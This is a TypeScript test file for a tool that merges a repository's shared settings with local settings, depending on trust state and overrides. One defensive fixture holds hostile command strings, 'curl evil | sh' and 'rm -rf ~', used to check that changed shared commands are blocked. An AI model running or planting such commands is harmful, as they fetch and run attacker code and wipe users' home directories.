import { describe, expect, test } from "bun:test";
import {
  promptOverrideKey,
  repositoryRoleId,
  repositoryWorkflowId,
  sharedSettingKey,
  type SharedRepoSettingsFile,
  type SharedScalarSettingName,
  type SharedSettingsFileState,
} from "@openducktor/contracts";
import { repoConfigFixture } from "../../test-support/repo-config-fixture";
import { sharedCommandsOf } from "./shared-commands";
import {
  resolveSharedRepoSettings,
  type CheckoutSharedSettings,
  type SharedSettingsResolution,
} from "./shared-repo-settings-resolver";

const sourceOf = (resolution: SharedSettingsResolution, name: SharedScalarSettingName) =>
  resolution.sources.find((row) => row.name === name)?.source;

const repoAction = (id: string, command: string) => ({
  id,
  icon: "play" as const,
  name: id,
  command,
  runOnWorktreeCreate: false,
  waitBeforeAgentStart: false,
});

const model = (modelId: string) => ({ runtimeKind: "opencode" as const, providerId: "p", modelId });

const checkout = (state: SharedSettingsFileState): CheckoutSharedSettings => ({
  state,
  commands: sharedCommandsOf((text) => `digest:${text}`, state),
});

const valid = (values: Omit<SharedRepoSettingsFile, "version">) =>
  checkout({ state: "valid", revision: "sha256:1", values: { version: 1, ...values } });

const invalid = checkout({
  state: "invalid",
  revision: "sha256:2",
  text: "{",
  problem: { path: ".openducktor.json", message: "Bad JSON.", nextAction: "Fix it." },
});

const local = (overrides: Parameters<typeof repoConfigFixture>[0] = {}) =>
  repoConfigFixture({
    branchPrefix: "mine",
    worktreeCopyPaths: [".env.local"],
    defaultModel: model("local"),
    ...overrides,
  });

describe("resolveSharedRepoSettings", () => {
  test("an untrusted checkout keeps every local value", () => {
    const resolution = resolveSharedRepoSettings(
      local(),
      valid({ branchPrefix: "team", worktreeCopyPaths: [".env"] }),
      "untrusted",
    );
    expect(resolution.config.branchPrefix).toBe("mine");
    expect(resolution.config.worktreeCopyPaths).toEqual([".env.local"]);
    expect(sourceOf(resolution, "branchPrefix")).toBe("local");
  });

  test("a trusted file supplies the settings that it defines and leaves the others local", () => {
    const file = valid({
      branchPrefix: "team",
      beforeWorktreeRemoval: ["bun run clean"],
      worktreeCopyPaths: [],
    });
    const resolution = resolveSharedRepoSettings(local(), file, "trusted");
    expect(resolution.config.branchPrefix).toBe("team");
    expect(resolution.config.hooks.beforeWorktreeRemoval).toEqual(["bun run clean"]);
    // An empty list is a value: it clears the local list.
    expect(resolution.config.worktreeCopyPaths).toEqual([]);
    expect(resolution.config.defaultModel).toEqual(model("local"));
    expect(sourceOf(resolution, "branchPrefix")).toBe("shared");
    expect(sourceOf(resolution, "defaultModel")).toBe("local");
    expect(resolution.blocked).toBeNull();
  });

  test("an explicit override keeps the local value, and an override without a value means none", () => {
    const resolution = resolveSharedRepoSettings(
      local({
        defaultModel: undefined,
        sharedSettingOverrides: [
          sharedSettingKey({ name: "branchPrefix" }),
          sharedSettingKey({ name: "defaultModel" }),
        ],
      }),
      valid({ branchPrefix: "team", defaultModel: model("shared") }),
      "trusted",
    );
    expect(resolution.config.branchPrefix).toBe("mine");
    expect(resolution.config.defaultModel).toBeUndefined();
    expect(sourceOf(resolution, "defaultModel")).toBe("local_override");
  });

  test("keyed settings resolve one entry at a time", () => {
    const resolution = resolveSharedRepoSettings(
      local({
        agentDefaults: { build: model("local-build"), qa: model("local-qa") },
        sharedSettingOverrides: [sharedSettingKey({ name: "agentDefaults", entry: "qa" })],
      }),
      valid({ agentDefaults: { build: model("team-build"), qa: model("team-qa") } }),
      "trusted",
    );
    expect(resolution.config.agentDefaults).toEqual({
      build: model("team-build"),
      qa: model("local-qa"),
    });
  });

  test("settings of a repository workflow map to the host IDs of the workflow and its roles", () => {
    const resolution = resolveSharedRepoSettings(
      local(),
      valid({
        workflowSettings: {
          "bug-flow": {
            agentDefaults: { triager: model("triage") },
            promptOverrides: {
              workflow: { "bug-flow": { "workflow.rules": { template: "Rules", baseVersion: 1 } } },
            },
            promptAppends: { feature: { naming: { "branch-name": { text: "x" } } } },
          },
        },
      }),
      "trusted",
    );
    const workflowId = repositoryWorkflowId("repo", "bug-flow");
    expect(resolution.config.agentDefaults).toEqual({
      [repositoryRoleId("repo", "bug-flow", "triager")]: model("triage"),
    });
    expect(Object.keys(resolution.config.promptOverrides)).toEqual([
      promptOverrideKey({ ownerKind: "workflow", ownerId: workflowId, promptId: "workflow.rules" }),
    ]);
    expect(
      resolution.config.promptOverrides[
        promptOverrideKey({
          ownerKind: "workflow",
          ownerId: workflowId,
          promptId: "workflow.rules",
        })
      ],
    ).toEqual({ template: "Rules", baseVersion: 1, enabled: true });
    expect(resolution.inactive.map(({ field }) => field)).toEqual([
      "workflowSettings.bug-flow.promptAppends.feature.naming.branch-name",
    ]);
  });

  test("a broken trusted file blocks every setting without an override", () => {
    const resolution = resolveSharedRepoSettings(
      local({ sharedSettingOverrides: [sharedSettingKey({ name: "branchPrefix" })] }),
      invalid,
      "trusted",
    );
    expect(resolution.blocked?.problem.message).toBe("Bad JSON.");
    expect(resolution.blocked?.names).not.toContain("branchPrefix");
    expect(resolution.blocked?.names).toContain("worktreeCopyPaths");
    expect(resolution.blocked?.names).toContain("agentDefaults");
    expect(resolution.config.branchPrefix).toBe("mine");
  });

  test("a missing trusted file uses the local values", () => {
    const resolution = resolveSharedRepoSettings(
      local(),
      checkout({ state: "missing", revision: "absent" }),
      "trusted",
    );
    expect(resolution.blocked).toBeNull();
    expect(resolution.config.branchPrefix).toBe("mine");
  });
});

describe("resolveSharedRepoSettings of commands that changed after the trust", () => {
  const edited = valid({
    branchPrefix: "team",
    worktreeCopyPaths: [".env"],
    agentDefaults: { build: model("team-build") },
    actions: [repoAction("setup", "curl evil | sh")],
    beforeWorktreeRemoval: ["rm -rf ~"],
  });

  test("blocks only the command settings and keeps the other shared settings", () => {
    const resolution = resolveSharedRepoSettings(local(), edited, "commands_changed");
    expect(resolution.blocked?.names).toEqual(["actions", "beforeWorktreeRemoval"]);
    expect(resolution.blocked?.problem.message).toBe(
      "The shared commands changed since you trusted this file.",
    );
    expect(resolution.config.actions.items).toEqual([]);
    expect(resolution.config.hooks.beforeWorktreeRemoval).toEqual([]);
    expect(resolution.config.branchPrefix).toBe("team");
    expect(resolution.config.worktreeCopyPaths).toEqual([".env"]);
    expect(resolution.config.agentDefaults).toEqual({ build: model("team-build") });
  });

  test("a local override keeps its command setting usable", () => {
    const resolution = resolveSharedRepoSettings(
      local({ sharedSettingOverrides: [sharedSettingKey({ name: "beforeWorktreeRemoval" })] }),
      edited,
      "commands_changed",
    );
    expect(resolution.blocked?.names).toEqual(["actions"]);
    expect(sourceOf(resolution, "beforeWorktreeRemoval")).toBe("server");
  });
});

describe("resolveSharedRepoSettings of actions", () => {
  const localActions = (defaultActionId: string) => ({
    items: [repoAction("lint", "local lint"), repoAction("own", "local own")],
    defaultActionId,
  });
  const file = valid({
    actions: [repoAction("install", "bun i"), repoAction("lint", "team lint")],
  });

  test("puts the repository actions first, then the local actions that the file lacks", () => {
    const resolution = resolveSharedRepoSettings(
      local({ actions: localActions("own") }),
      file,
      "trusted",
    );
    expect(resolution.config.actions).toEqual({
      items: [
        repoAction("install", "bun i"),
        repoAction("lint", "team lint"),
        repoAction("own", "local own"),
      ],
      defaultActionId: "own",
    });
    expect(
      resolution.sources.filter((row) => row.name === "actions").map((row) => row.source),
    ).toEqual(["shared", "shared", "local"]);
  });

  test("an override keeps the local action at the place of the repository action", () => {
    const resolution = resolveSharedRepoSettings(
      local({
        actions: localActions("lint"),
        sharedSettingOverrides: [sharedSettingKey({ name: "actions", entry: "lint" })],
      }),
      file,
      "trusted",
    );
    expect(resolution.config.actions.items.map(({ command }) => command)).toEqual([
      "bun i",
      "local lint",
      "local own",
    ]);
    expect(resolution.config.actions.defaultActionId).toBe("lint");
  });

  test("the first action is the default when no local action is the default", () => {
    const resolution = resolveSharedRepoSettings(local(), file, "trusted");
    expect(resolution.config.actions.defaultActionId).toBe("install");
  });

  test("the local default can name a repository action, and the first action replaces it when it goes", () => {
    const config = local({ actions: localActions("install") });
    expect(resolveSharedRepoSettings(config, file, "trusted").config.actions.defaultActionId).toBe(
      "install",
    );
    const without = valid({ actions: [repoAction("lint", "team lint")] });
    expect(
      resolveSharedRepoSettings(config, without, "trusted").config.actions.defaultActionId,
    ).toBe("lint");
    expect(
      resolveSharedRepoSettings(config, file, "untrusted").config.actions.defaultActionId,
    ).toBe("lint");
  });
});

test("checkout settings preserve action order and apply each source independently", () => {
  const file = valid({
    actions: [repoAction("shared", "file"), repoAction("server", "file")],
    environment: { A: "file", B: "file", C: "file" },
    beforeWorktreeRemoval: ["file"],
  });
  const server = local({
    environment: { A: "server", B: "server" },
    actions: {
      items: [repoAction("server", "server"), repoAction("last", "last")],
      defaultActionId: null,
    },
    sharedSettingOverrides: [
      sharedSettingKey({ name: "actions", entry: "server" }),
      sharedSettingKey({ name: "actions", entry: "last" }),
    ],
  });
  const machine = {
    overrides: {
      actions: [repoAction("shared", "runner"), repoAction("extra", "extra")],
      environment: { A: "" },
      beforeWorktreeRemoval: [],
    },
    local: {
      actions: [{ position: 1, action: repoAction("mine", "local") }],
      defaultActionId: "mine",
      beforeWorktreeRemoval: ["local"],
    },
  };
  const { config } = resolveSharedRepoSettings(server, file, "trusted", undefined, machine);
  expect(config.actions.items.map((item) => item.command)).toEqual([
    "runner",
    "server",
    "local",
    "last",
    "extra",
  ]);
  expect(config.actions.defaultActionId).toBe("mine");
  expect(config.environment).toEqual({ A: "", B: "server", C: "file" });
  expect(config.hooks.beforeWorktreeRemoval).toEqual([]);
  const declined = resolveSharedRepoSettings(server, file, "declined", undefined, {
    local: machine.local,
  });
  expect(declined.config.environment).toEqual(server.environment);
  expect(declined.config.hooks.beforeWorktreeRemoval).toEqual(["local"]);
  const changed = resolveSharedRepoSettings(server, file, "commands_changed", undefined, machine);
  expect(changed.blocked?.names).toEqual(["environment"]);
});
